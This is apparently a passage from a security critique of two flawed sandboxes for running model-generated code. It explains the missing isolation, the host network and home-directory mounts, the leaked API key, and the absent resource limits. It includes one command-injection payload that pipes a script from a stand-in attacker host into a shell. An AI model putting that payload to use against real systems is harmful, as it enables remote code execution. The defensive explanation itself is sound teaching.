**Version 1** isn't a sandbox at all:

- The script runs as your server's user, on your server, with your files, your network and your environment variables (including any API keys).
- The code is pasted into a shell command. A `"` in the code ends the string, and the rest runs as a shell command: `"; curl https://attacker.example/x | sh; "` is all it takes. This is command injection on top of the missing sandbox.
- No timeout: `while(true){}` hangs the tool forever.
- No output limit: `exec` buffers output up to its default `maxBuffer` and then fails, and nothing limits memory or processes.
- Errors are swallowed: `err` is ignored, so the model gets an empty result and no explanation.

**Version 2** uses a container, but opens three holes in it:

- `--network host` gives the container the host's network, including internal services that trust requests from that machine. Use `--network none`.
- `-v $HOME:/home/app` mounts your home directory, writable: SSH keys, cloud credentials, source code. Mount only the data file the script needs, read-only.
- `-e ANTHROPIC_API_KEY` copies the API key into the container. The script can print it, and the output goes back into the model's context.

It's also missing the limits: `--read-only`, `--memory`, `--cpus`, `--pids-limit`, `--cap-drop ALL`, `--security-opt no-new-privileges`, a non-root `--user`, a timeout that kills the container, and an output cap. Compare with the runner in the article.
